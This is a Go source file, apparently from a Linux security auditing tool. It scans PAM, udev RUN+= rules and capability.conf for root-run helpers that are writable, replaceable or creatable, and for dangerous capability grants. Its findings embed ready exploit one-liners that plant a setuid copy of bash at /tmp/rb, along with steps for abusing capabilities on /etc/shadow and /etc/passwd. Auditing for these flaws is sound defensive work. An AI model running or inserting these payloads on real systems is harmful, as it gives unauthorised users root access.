// pam_cap.so, /etc/security/capability.conf is never read and grants nothing.
func pamCapLoadedBy(t probe.Target) string {
	for _, pf := range pamConfigFiles(t) {
		body, err := t.Read(pf)
		if err != nil {
			continue
		}
		for _, line := range joinContinuations(body) {
			for _, tok := range strings.Fields(stripComment(line)) {
				if path.Base(tok) == "pam_cap.so" {
					return pf
				}
			}
		}
	}
	return ""
}

// extractPamExecTargets returns absolute executable/script paths invoked by
// pam_exec.so directives in a PAM configuration file.
func extractPamExecTargets(content string) []string {
	out, _ := extractPamExec(content)
	return out
}

// extractPamExec is extractPamExecTargets plus the set of targets passed as a
// script operand to an interpreter (pam_exec.so /bin/sh /x): those need no #!.
func extractPamExec(content string) (out []string, interp map[string]bool) {
	interp = map[string]bool{}
	seen := map[string]bool{}
	add := func(p string) {
		if strings.HasPrefix(p, "/") && !isVirtualPath(p) && !seen[p] {
			seen[p] = true
			out = append(out, p)
		}
	}

	for _, line := range joinContinuations(content) {
		line = stripComment(line)
		if line == "" {
			continue
		}
		tokens := tokenizeRespectingBrackets(line)
		modIdx := -1
		for i, tok := range tokens {
			if path.Base(tok) == "pam_exec.so" {
				modIdx = i
				break
			}
		}
		if modIdx < 0 || modIdx+1 >= len(tokens) {
			continue
		}

		// Options to pam_exec.so (debug, expose_authtok, seteuid, quiet, quiet_log,
		// stdout, wait_status, log=/path, type=...) precede the command; none of
		// them starts with '/'. The first token starting with '/' is the command.
		args := tokens[modIdx+1:]
		cmdIdx := -1
		for i, arg := range args {
			cleaned := strings.Trim(arg, "\"'")
			if strings.HasPrefix(cleaned, "/") {
				cmdIdx = i
				add(cleaned)
				break
			}
		}
		if cmdIdx < 0 {
			continue
		}
		prog := strings.Trim(args[cmdIdx], "\"'")
		if interpreters[path.Base(prog)] {
			if script := firstScriptOperand(args[cmdIdx+1:]); script != "" {
				add(script)
				interp[script] = true
			}
		}
	}
	return out, interp
}

// tokenizeRespectingBrackets splits whitespace-separated tokens while keeping a
// PAM bracketed control clause like "[success=1 default=ignore]" together.
func tokenizeRespectingBrackets(line string) []string {
	var tokens []string
	var cur strings.Builder
	inBracket := false
	flush := func() {
		if cur.Len() > 0 {
			tokens = append(tokens, cur.String())
			cur.Reset()
		}
	}
	for i := 0; i < len(line); i++ {
		c := line[i]
		switch {
		case c == '[' && !inBracket:
			flush()
			inBracket = true
			cur.WriteByte(c)
		case c == ']' && inBracket:
			cur.WriteByte(c)
			inBracket = false
			flush()
		case (c == ' ' || c == '\t') && !inBracket:
			flush()
		default:
			cur.WriteByte(c)
		}
	}
	flush()
	return tokens
}

var udevRuleDirs = []string{
	"/etc/udev/rules.d",
	"/lib/udev/rules.d",
	"/usr/lib/udev/rules.d",
}

// scanUdevRunHelpers extracts RUN+="..." / RUN+='...' (and RUN= / RUN{program}+=)
// helper paths starting with '/' from /etc/udev/rules.d, /lib/udev/rules.d, and
// /usr/lib/udev/rules.d, reporting writable or replaceable targets.
func scanUdevRunHelpers(t probe.Target, reportedDirActor map[string]string) []probe.Finding {
	seenRealDir := map[string]bool{}
	seenTarget := map[string]bool{}
	var refs []helperRef

	for _, dir := range udevRuleDirs {
		if !t.Exists(dir) {
			continue
		}
		realDir, err := filepath.EvalSymlinks(t.Path(dir))
		if err != nil {
			realDir = t.Path(dir)
		}
		if seenRealDir[realDir] {
			continue // merged-/usr: /lib/udev/rules.d -> /usr/lib/udev/rules.d
		}
		seenRealDir[realDir] = true

		for _, entry := range t.Entries(dir) {
			if entry.IsDir() || !strings.HasSuffix(entry.Name(), ".rules") || strings.HasPrefix(entry.Name(), ".") {
				continue
			}
			ruleFile := path.Join(dir, entry.Name())
			body, err := t.Read(ruleFile)
			if err != nil {
				continue
			}
			targets, interp := extractUdevRun(body)
			for _, target := range targets {
				if !seenTarget[target] {
					seenTarget[target] = true
					refs = append(refs, helperRef{target: target, source: ruleFile, viaInterp: interp[target]})
				}
			}
		}
	}

	var findings []probe.Finding
	for _, ref := range refs {
		findings = append(findings, checkHelperTarget(t, ref.target,
			"is executed as root by systemd-udevd via RUN+= ("+ref.source+")",
			"replace the udev RUN+= helper executed as root by systemd-udevd ("+ref.source+")",
			"holds missing udev RUN+= helper "+ref.target+" referenced by "+ref.source+", allowing creation of a root-executed script",
			"runs as root on matching udev event, then: /tmp/rb -p",
			ref.viaInterp, reportedDirActor,
		)...)
	}
	return findings
}

// extractUdevRunTargets parses udev rules for RUN+="...", RUN+='...', RUN="...",
// RUN='...', and RUN{program}+="..." external program invocations.
func extractUdevRunTargets(content string) []string {
	out, _ := extractUdevRun(content)
	return out
}

// extractUdevRun is extractUdevRunTargets plus the set of targets passed as a
// script operand to an interpreter (RUN+="/bin/sh /x"): those need no #!.
func extractUdevRun(content string) (out []string, interp map[string]bool) {
	interp = map[string]bool{}
	seen := map[string]bool{}
	add := func(p string) {
		if strings.HasPrefix(p, "/") && !strings.ContainsAny(p, "$%") && !isVirtualPath(p) && !seen[p] {
			seen[p] = true
			out = append(out, p)
		}
	}

	for _, raw := range joinContinuations(content) {
		line := strings.TrimSpace(raw)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		for _, cmdStr := range findUdevRunValues(line) {
			fields := strings.Fields(cmdStr)
			if len(fields) == 0 {
				continue
			}
			prog := strings.Trim(fields[0], "\"'")
			if !strings.HasPrefix(prog, "/") {
				continue
			}
			add(prog)
			if interpreters[path.Base(prog)] {
				if script := firstScriptOperand(fields[1:]); script != "" {
					add(script)
					interp[script] = true
				}
			}
		}
	}
	return out, interp
}

// findUdevRunValues extracts the quoted command string from every RUN+= / RUN= /
// RUN{program}+= / RUN{program}= key on a udev rule line (skipping RUN{builtin}).
func findUdevRunValues(line string) []string {
	var values []string
	i := 0
	for i < len(line) {
		idx := strings.Index(line[i:], "RUN")
		if idx < 0 {
			break
		}
		pos := i + idx
		// Ensure "RUN" is at a key boundary (start of line, whitespace, or comma).
		if pos > 0 {
			prev := line[pos-1]
			if prev != ' ' && prev != '\t' && prev != ',' {
				i = pos + 3
				continue
			}
		}
		rest := line[pos+3:]
		if strings.HasPrefix(rest, "{builtin}") {
			i = pos + 3 + len("{builtin}")
			continue
		}
		if strings.HasPrefix(rest, "{program}") {
			rest = rest[len("{program}"):]
		}
		rest = strings.TrimLeft(rest, " \t")
		switch {
		case strings.HasPrefix(rest, "+="):
			rest = rest[2:]
		case strings.HasPrefix(rest, "=") && !strings.HasPrefix(rest, "=="):
			rest = rest[1:]
		default:
			i = pos + 3
			continue
		}
		rest = strings.TrimLeft(rest, " \t")
		if len(rest) == 0 || (rest[0] != '"' && rest[0] != '\'') {
			i = pos + 3
			continue
		}
		quote := rest[0]
		val, consumed := readQuoted(rest[1:], quote)
		values = append(values, val)
		i = (len(line) - len(rest)) + 1 + consumed
	}
	return values
}

func readQuoted(s string, quote byte) (string, int) {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		if s[i] == '\\' && i+1 < len(s) {
			i++
			b.WriteByte(s[i])
			continue
		}
		if s[i] == quote {
			return b.String(), i + 1
		}
		b.WriteByte(s[i])
	}
	return b.String(), len(s)
}

func checkHelperTarget(
	t probe.Target,
	target, writeEffect, replaceEffect, missingDirEffect, runComment string,
	viaInterp bool, reportedDirActor map[string]string,
) []probe.Finding {
	parentDir := path.Dir(target)
	parentActor, parentReported := reportedDirActor[parentDir]

	perm, exists, _ := t.StatFile(target)
	if exists {
		appendOnly, aoKnown := appendOnlyProbe(t, target)
		if f, writable := t.Writable(perm, writeEffect); writable {
			if parentReported && actorCovers(parentActor, f.Actor) {
				return nil
			}
			if aoKnown && appendOnly {
				// chattr +a: the actor can append but cannot truncate/overwrite the
				// file. Appending lines to a root-run SCRIPT is still code execution
				// (via >>); appending to a compiled program is inert; an unreadable
				// target cannot be confirmed as a script, so report it unconfirmed.
				return appendOnlyHelperFinding(t, f, target, runComment, viaInterp)
			}
			f.Exploit = fmt.Sprintf(`printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > %s && chmod +x %s   # %s`,
				target, target, runComment)
			return []probe.Finding{f}
		}
		if parentReported {
			return nil
		}
		if aoKnown && appendOnly {
			// An append-only file cannot be renamed or deleted, so the writable-parent
			// "replace the file" path does not work (VM-verified: rename refused under
			// +a). Suppress to avoid a false positive.
			return nil
		}
		if rf, replaceable := t.ReplaceableFor(target, "root", replaceEffect); replaceable {
			rf.Exploit = fmt.Sprintf(`mv %s %s.orig && printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > %s && chmod +x %s   # %s`,
				target, target, target, target, runComment)
			return []probe.Finding{rf}
		}
		return nil
	}

	// If the referenced helper does not exist at all, a writable parent directory
	// lets an attacker create it from scratch.
	if !t.Exists(target) && !parentReported {
		if df, creatable := t.CanCreateIn(parentDir, "root", missingDirEffect); creatable {
			df.Exploit = fmt.Sprintf(`printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > %s && chmod +x %s   # %s`,
				target, target, runComment)
			return []probe.Finding{df}
		}
	}
	return nil
}

// appendOnlyHelperFinding adjusts a writable finding for an append-only (chattr
// +a) helper target. f is the writable finding t.Writable already produced (actor,
// gains, effect). The actor can only append:
//   - a readable script (#! shebang): a real path, append the payload with >>;
//   - a target the config runs as an interpreter's script operand (viaInterp, e.g.
//     RUN+="/bin/sh /x"): the interpreter runs its lines with or without a #!, so
//     an appended line runs as root (VM-verified, Ubuntu 16.04) - a real path;
//   - a readable non-script run directly (e.g. an ELF): appending is inert, suppress;
//   - an unreadable target: cannot confirm it is a script, report LOW unconfirmed.
func appendOnlyHelperFinding(t probe.Target, f probe.Finding, target, runComment string, viaInterp bool) []probe.Finding {
	body, err := t.Read(target)
	if err != nil {
		f.Evidence += " (append-only, chattr +a; not readable to confirm it is a script - unconfirmed)"
		f.Exploit = fmt.Sprintf(`printf 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' >> %s   # append-only, if a shell script: %s`, target, runComment)
		f.Sev = probe.SevLow
		return []probe.Finding{f}
	}
	if viaInterp && !hasShebang(body) {
		f.Evidence += " (append-only, chattr +a: can append but not overwrite; run as an interpreter's script operand, so no #! line is needed)"
		f.Exploit = fmt.Sprintf(`printf '\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' >> %s   # the interpreter runs the appended line; %s`, target, runComment)
		return []probe.Finding{f}
	}
	if !hasShebang(body) {
		return nil // appending bytes to a compiled program run directly does not execute them
	}
	f.Evidence += " (append-only, chattr +a: can append but not overwrite)"
	f.Exploit = fmt.Sprintf(`printf 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' >> %s   # appended line runs when the script does; %s`, target, runComment)
	return []probe.Finding{f}
}

func firstScriptOperand(args []string) string {
	for _, raw := range args {
		tok := strings.Trim(raw, "\"';)")
		if tok == "-c" || tok == "-e" {
			return ""
		}
		if strings.HasPrefix(tok, "/") && !strings.ContainsAny(tok, "$%") && !isVirtualPath(tok) {
			return tok
		}
	}
	return ""
}

func joinContinuations(content string) []string {
	var lines []string
	var cur strings.Builder
	for _, raw := range strings.Split(content, "\n") {
		raw = strings.TrimRight(raw, "\r")
		trimmed := strings.TrimSpace(raw)
		if strings.HasPrefix(trimmed, "#") && cur.Len() == 0 {
			continue
		}
		if strings.HasSuffix(raw, "\\") {
			cur.WriteString(strings.TrimSuffix(raw, "\\"))
			cur.WriteByte(' ')
			continue
		}
		cur.WriteString(raw)
		lines = append(lines, cur.String())
		cur.Reset()
	}
	if cur.Len() > 0 {
		lines = append(lines, cur.String())
	}
	return lines
}

func stripComment(line string) string {
	if idx := strings.IndexByte(line, '#'); idx >= 0 {
		line = line[:idx]
	}
	return strings.TrimSpace(line)
}

func isVirtualPath(p string) bool {
	return strings.HasPrefix(p, "/dev/") || strings.HasPrefix(p, "/proc/") || strings.HasPrefix(p, "/sys/")
}

// pamCapRule describes one dangerous capability grant in /etc/security/capability.conf.
type pamCapRule struct {
	sev    probe.Severity
	gains  string
	effect string
	cmd    string
}

// dangerousPamCaps mirrors T-06's dangerous capability set for pam_cap.so grants.
var dangerousPamCaps = map[string]pamCapRule{
	"all": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants all Linux capabilities via pam_cap.so on login, which is unconstrained root",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and execute a root shell",
	},
	"cap_setuid": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_setuid via pam_cap.so: processes inheriting it can call setuid(0) and become root",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and invoke setuid(0)",
	},
	"cap_setgid": {
		sev:    probe.SevHigh,
		gains:  "a privileged group (disk/shadow/docker), then root",
		effect: "grants cap_setgid via pam_cap.so: processes inheriting it can assume gid 0 or shadow/docker",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and assume a privileged GID",
	},
	"cap_setpcap": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_setpcap via pam_cap.so: allows raising capabilities including cap_setuid",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and raise cap_setuid",
	},
	"cap_sys_admin": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_sys_admin via pam_cap.so: mount filesystems, ptrace, or manipulate namespaces (effectively root)",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and abuse cap_sys_admin",
	},
	"cap_sys_module": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_sys_module via pam_cap.so: load a kernel module whose code runs as root",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and load a kernel module",
	},
	"cap_sys_rawio": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_sys_rawio via pam_cap.so: read and write physical memory or raw devices",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and access raw memory/devices",
	},
	"cap_dac_override": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_dac_override via pam_cap.so: bypass write permissions on any file, /etc/passwd and /etc/shadow included",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and overwrite /etc/passwd or /etc/shadow",
	},
	"cap_dac_read_search": {
		sev:    probe.SevMedium,
		gains:  "root-level read of any file (e.g. /etc/shadow, then crack offline)",
		effect: "grants cap_dac_read_search via pam_cap.so: read any file on the host, /etc/shadow included",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and read /etc/shadow to crack offline",
	},
	"cap_sys_ptrace": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_sys_ptrace via pam_cap.so: attach to root-owned processes and inject code",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and ptrace a root process",
	},
	"cap_chown": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_chown via pam_cap.so: take ownership of protected root files such as /etc/shadow and rewrite them",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and chown /etc/shadow",
	},
	"cap_fowner": {
		sev:    probe.SevCritical,
		gains:  "root",
		effect: "grants cap_fowner via pam_cap.so: bypass ownership checks to chmod sensitive files such as /etc/passwd",
		cmd:    "log in with pam_cap.so active; verify CapInh/CapAmb via capsh --print and chmod 0666 /etc/passwd",
	},
}

const capabilityConfPath = "/etc/security/capability.conf"

// scanCapabilityConf parses /etc/security/capability.conf (if readable) and flags
// dangerous Linux capability grants to non-root, non-admin accounts, groups, or '*'.
func scanCapabilityConf(t probe.Target) []probe.Finding {
	content, err := t.Read(capabilityConfPath)
	if err != nil {
		return nil
	}

	// capability.conf is only read by pam_cap.so. A grant with no PAM stack
	// loading the module is dormant: not reported (VM-verified 2026-12-21, where
	// a dormant cap_setuid grant was previously reported CRITICAL).
	loadedBy := pamCapLoadedBy(t)
	if loadedBy == "" {
		return nil
	}

	adminUsers := t.AdminUsers()
	var findings []probe.Finding

	for _, raw := range joinContinuations(content) {
		line := stripComment(raw)
		if line == "" {
			continue
		}
		fields := strings.Fields(line)
		if len(fields) < 2 {
			continue
		}

		capSpec := fields[0]
		if strings.EqualFold(capSpec, "none") {
			continue
		}

		caps := parsePamCapNames(capSpec)
		if len(caps) == 0 {
			continue
		}

		for _, subj := range fields[1:] {
			actor, report := capabilitySubjectActor(t, subj, adminUsers)
			if !report {
				continue
			}
			for _, c := range caps {
				rule, dangerous := dangerousPamCaps[c.canonical]
				if !dangerous {
					continue
				}
				// "^cap" (libcap >= 2.49) raises the capability into the ambient set,
				// so every program the user runs holds it: the full rule severity.
				// A plain entry only sets the inheritable set, which is effective
				// solely in programs whose file inheritable set also names the
				// capability (setcap cap_x+ei): a real but conditional path.
				sev, gains := rule.sev, rule.gains
				evidence := fmt.Sprintf("grants %s to %s (ambient; pam_cap.so loaded by %s)", c.raw, subj, loadedBy)
				if !c.ambient {
					sev = probe.SevMedium
					gains = rule.gains + " (only through a program whose file inheritable set includes " + c.canonical + ")"
					evidence = fmt.Sprintf("grants %s to %s (inheritable only; pam_cap.so loaded by %s)", c.raw, subj, loadedBy)
				}
				findings = append(findings, probe.Finding{
					Path:     capabilityConfPath,
					Evidence: evidence,
					Actor:    actor,
					Gains:    gains,
					Effect:   rule.effect,
					Command:  "remove the " + c.raw + " grant for " + subj + " from " + capabilityConfPath,
					Confirm:  "grep -n " + probe.ShellQuote(subj) + " " + capabilityConfPath + "   # the grant line; pam_cap.so must be loaded",
					Exploit:  rule.cmd,
					Sev:      sev,
				})
			}
		}
	}

	return findings
}

type parsedPamCap struct {
	raw       string
	canonical string
	ambient   bool // "^cap": raised into the ambient set, effective in every program
}

// parsePamCapNames splits a capability.conf capability list (e.g.
// "cap_setuid,^cap_dac_override" or "all"), ignoring negated bounding-set drops
// ("!cap_sys_module", "!%cap_sys_admin") which restrict rather than grant access.
func parsePamCapNames(spec string) []parsedPamCap {
	var out []parsedPamCap
	for _, item := range strings.Split(spec, ",") {
		item = strings.TrimSpace(item)
		if item == "" || strings.HasPrefix(item, "!") || strings.HasPrefix(item, "%") {
			continue
		}
		canon := strings.ToLower(strings.TrimPrefix(item, "^"))
		if canon == "" || canon == "none" {
			continue
		}
		out = append(out, parsedPamCap{raw: strings.ToLower(item), canonical: canon, ambient: strings.HasPrefix(item, "^")})
	}
	return out
}

func capabilitySubjectActor(t probe.Target, subj string, adminUsers map[string]bool) (string, bool) {
	if subj == "*" {
		return "any user on the system", true
	}
	if strings.HasPrefix(subj, "@") {
		group := strings.TrimPrefix(subj, "@")
		if group == "" {
			return "", false
		}
		confers, known := t.GroupConfersAccess(group, "root")
		if known && !confers {
			return "", false
		}
		if known {
			hasNonAdmin := false
			for _, m := range t.UnprivilegedMembers(group) {
				if !adminUsers[m] {
					hasNonAdmin = true
					break
				}
			}
			if !hasNonAdmin {
				return "", false
			}
		}
		return "members of group " + group, true
	}
	if subj == "root" || adminUsers[subj] {
		return "", false
	}
	if acct, ok := t.AccountByName(subj); ok && acct.UID == 0 {
		return "", false
	}
	return "user " + subj, true
}
